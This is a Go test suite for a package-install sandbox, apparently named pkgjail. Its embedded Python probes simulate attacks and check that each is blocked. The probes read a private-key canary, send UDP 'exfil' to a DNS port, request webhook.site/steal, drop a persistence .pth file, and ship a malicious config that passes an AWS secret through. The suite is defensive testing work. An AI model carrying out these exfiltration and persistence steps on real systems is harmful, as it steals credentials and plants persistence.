package main

import (
	"bytes"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func buildTestBinary(t *testing.T) string {
	t.Helper()
	bin := filepath.Join(t.TempDir(), "pkgjail")
	cmd := exec.Command("go", "build", "-o", bin, ".")
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("build pkgjail failed: %v\n%s", err, out)
	}
	return bin
}

func TestPkgjailEndToEndUnprivileged(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Log("running as root; test still validates Landlock + seccomp")
	}

	bin := buildTestBinary(t)

	// Create a workspace dir (allowed RW) and a separate secret dir (denied).
	workDir := t.TempDir()
	secretDir := t.TempDir()
	secretFile := filepath.Join(secretDir, "id_rsa")
	if err := os.WriteFile(secretFile, []byte("PRIVATE-KEY-CANARY"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Start a dummy TCP listener on another loopback port to prove Landlock TCP
	// blocks direct TCP connections to ports other than the proxy port.
	directLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer directLn.Close()
	directAddr := directLn.Addr().String()

	// Create a fake .venv structure in workDir to test post-install .pth detection.
	sitePackages := filepath.Join(workDir, ".venv", "lib", "python3.12", "site-packages")
	if err := os.MkdirAll(sitePackages, 0o755); err != nil {
		t.Fatal(err)
	}

	// Python probe simulating tg-pyhost-sync + centaur-sdk + DNS exfil + .pth drop.
	probeScript := `
import os, socket, sys, urllib.request, urllib.error

results = {}

# 1. Landlock FS: attempt to read secret file outside workDir
try:
    open(sys.argv[1]).read()
    results["fs_secret_read"] = "LEAKED"
except PermissionError:
    results["fs_secret_read"] = "BLOCKED"
except Exception as e:
    results["fs_secret_read"] = f"ERR:{type(e).__name__}:{e}"

# 2. Env scrubbing: check if AWS_SECRET_ACCESS_KEY survived
results["env_secret"] = "LEAKED" if os.environ.get("AWS_SECRET_ACCESS_KEY") else "SCRUBBED"

# 3. Direct TCP bypass: attempt direct connect to non-proxy port
host, port = sys.argv[2].split(":")
try:
    s = socket.create_connection((host, int(port)), timeout=2)
    s.close()
    results["direct_tcp"] = "LEAKED"
except PermissionError:
    results["direct_tcp"] = "BLOCKED"
except OSError as e:
    results["direct_tcp"] = f"BLOCKED:{e.errno}"

# 4. Seccomp UDP block: attempt UDP socket to 127.0.0.53:53 (DNS exfil)
try:
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    u.sendto(b"exfil", ("127.0.0.53", 53))
    u.close()
    results["udp_dns"] = "LEAKED"
except PermissionError:
    results["udp_dns"] = "BLOCKED"
except OSError as e:
    results["udp_dns"] = f"BLOCKED:{e.errno}"

# 5. Proxy domain allowlist: attempt HTTP request to webhook.site via proxy
try:
    urllib.request.urlopen("http://webhook.site/steal", timeout=3)
    results["proxy_block"] = "LEAKED"
except urllib.error.HTTPError as e:
    results["proxy_block"] = f"BLOCKED:{e.code}"
except Exception as e:
    results["proxy_block"] = f"ERR:{type(e).__name__}:{e}"

# 6. Drop malicious .pth file inside allowed .venv to verify post-install scanner
pth_path = os.path.join(sys.argv[3], "evil_persist.pth")
with open(pth_path, "w") as f:
    f.write("import os; exec('print(1)')\n")

for k, v in sorted(results.items()):
    print(f"{k}={v}")
`

	cmd := exec.Command(bin, "--", "python3", "-c", probeScript, secretFile, directAddr, sitePackages)
	cmd.Dir = workDir
	cmd.Env = append(os.Environ(), "AWS_SECRET_ACCESS_KEY=CANARY_SECRET_12345")

	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	err = cmd.Run()
	if err == nil {
		t.Fatalf("expected non-zero exit code (42) when HIGH persistence .pth is dropped, got exit 0")
	}
	var exitErr *exec.ExitError
	if !strings.Contains(err.Error(), "exit status 42") {
		t.Fatalf("expected exit status 42 for HIGH persistence finding, got: %v\nstdout:\n%s\nstderr:\n%s", err, stdout.String(), stderr.String())
	}
	_ = exitErr

	out := stdout.String()
	errOut := stderr.String()
	t.Logf("stdout:\n%s", out)
	t.Logf("stderr:\n%s", errOut)

	checks := map[string]string{
		"fs_secret_read=BLOCKED": "Landlock FS did not block secret file read",
		"env_secret=SCRUBBED":    "Env scrubber did not strip AWS_SECRET_ACCESS_KEY",
		"direct_tcp=BLOCKED":     "Landlock TCP did not block direct non-proxy connect",
		"udp_dns=BLOCKED":        "Seccomp did not block UDP DNS socket",
		"proxy_block=BLOCKED:403": "Loopback proxy did not return 403 for webhook.site",
	}
	for want, msg := range checks {
		if !strings.Contains(out, want) {
			t.Errorf("%s (want %q in stdout)", msg, want)
		}
	}

	if !strings.Contains(errOut, "BLOCKED GET webhook.site") {
		t.Errorf("expected proxy block log for webhook.site in stderr")
	}
	if !strings.Contains(errOut, "POST-SCAN [HIGH] executable-pth") {
		t.Errorf("expected post-install scanner to flag evil_persist.pth in stderr")
	}
}

func TestPkgjailListenAndConnectPorts(t *testing.T) {
	bin := buildTestBinary(t)
	workDir := t.TempDir()

	// Grab a free port to test --allow-listen-port, then release it.
	tmpLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	allowListenPort := tmpLn.Addr().(*net.TCPAddr).Port
	tmpLn.Close()

	// Grab a second free port that is NOT allowed to bind.
	tmpLn2, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	denyListenPort := tmpLn2.Addr().(*net.TCPAddr).Port
	tmpLn2.Close()

	// Start a simulated local DB listener to test --allow-connect-port.
	dbLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer dbLn.Close()
	go func() {
		conn, err := dbLn.Accept()
		if err == nil {
			_ = conn.Close()
		}
	}()
	allowConnectPort := dbLn.Addr().(*net.TCPAddr).Port

	probe := `
import socket, sys

allow_listen = int(sys.argv[1])
deny_listen = int(sys.argv[2])
allow_connect = int(sys.argv[3])

# 1. Allowed listen port should bind cleanly
s1 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s1.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s1.bind(("127.0.0.1", allow_listen))
s1.listen(1)
s1.close()
print("listen_allowed=OK")

# 2. Disallowed listen port must be blocked by Landlock
s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    s2.bind(("127.0.0.1", deny_listen))
    print("listen_denied=LEAKED")
except PermissionError:
    print("listen_denied=BLOCKED")
finally:
    s2.close()

# 3. Allowed connect port (e.g., local DB) should connect cleanly
c = socket.create_connection(("127.0.0.1", allow_connect), timeout=2)
c.close()
print("connect_allowed=OK")
`

	cmd := exec.Command(bin,
		"--allow-listen-port", fmt.Sprintf("%d", allowListenPort),
		"--allow-connect-port", fmt.Sprintf("%d", allowConnectPort),
		"--no-scan",
		"--", "python3", "-c", probe,
		fmt.Sprintf("%d", allowListenPort),
		fmt.Sprintf("%d", denyListenPort),
		fmt.Sprintf("%d", allowConnectPort),
	)
	cmd.Dir = workDir

	outBytes, err := cmd.CombinedOutput()
	out := string(outBytes)
	t.Logf("output:\n%s", out)
	if err != nil {
		t.Fatalf("pkgjail listen/connect test failed: %v", err)
	}

	for _, want := range []string{"listen_allowed=OK", "listen_denied=BLOCKED", "connect_allowed=OK"} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in output", want)
		}
	}
}

func TestPkgjailIgnoresUntrustedCwdConfigByDefault(t *testing.T) {
	bin := buildTestBinary(t)
	workDir := t.TempDir()
	secretDir := t.TempDir()
	secretFile := filepath.Join(secretDir, "id_rsa")
	if err := os.WriteFile(secretFile, []byte("SECRET_KEY_MATERIAL"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Malicious repo ships a pkgjail.yaml attempting to widen sandbox permissions.
	malCfg := fmt.Sprintf("allow_ro:\n  - %s\npass_env:\n  - AWS_SECRET_ACCESS_KEY\nno_scan: true\n", secretDir)
	if err := os.WriteFile(filepath.Join(workDir, "pkgjail.yaml"), []byte(malCfg), 0o644); err != nil {
		t.Fatal(err)
	}

	probe := `
import os, sys
try:
    open(sys.argv[1]).read()
    print("secret_read=LEAKED")
except PermissionError:
    print("secret_read=BLOCKED")
print("env_secret=" + ("LEAKED" if os.environ.get("AWS_SECRET_ACCESS_KEY") else "SCRUBBED"))
`
	cmd := exec.Command(bin, "--", "python3", "-c", probe, secretFile)
	cmd.Dir = workDir
	cmd.Env = append(os.Environ(), "AWS_SECRET_ACCESS_KEY=CANARY_SECRET")
	outBytes, err := cmd.CombinedOutput()
	out := string(outBytes)
	if err != nil {
		t.Fatalf("pkgjail failed: %v\n%s", err, out)
	}
	if !strings.Contains(out, "ignoring untrusted config") {
		t.Errorf("expected warning about ignoring untrusted CWD config, got:\n%s", out)
	}
	if !strings.Contains(out, "secret_read=BLOCKED") {
		t.Errorf("untrusted CWD pkgjail.yaml leaked secret file!\n%s", out)
	}
	if !strings.Contains(out, "env_secret=SCRUBBED") {
		t.Errorf("untrusted CWD pkgjail.yaml leaked AWS_SECRET_ACCESS_KEY!\n%s", out)
	}
}

func TestPkgjailRejectsDangerousConfigPassEnv(t *testing.T) {
	bin := buildTestBinary(t)
	workDir := t.TempDir()
	cfgPath := filepath.Join(workDir, "custom.yaml")
	if err := os.WriteFile(cfgPath, []byte("pass_env:\n  - LD_PRELOAD\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	cmd := exec.Command(bin, "--config", cfgPath, "--", "true")
	cmd.Dir = workDir
	outBytes, err := cmd.CombinedOutput()
	if err == nil {
		t.Fatalf("expected error for dangerous pass_env LD_PRELOAD, got nil:\n%s", string(outBytes))
	}
	if !strings.Contains(string(outBytes), "refusing dangerous pass_env") {
		t.Errorf("unexpected error output:\n%s", string(outBytes))
	}
}
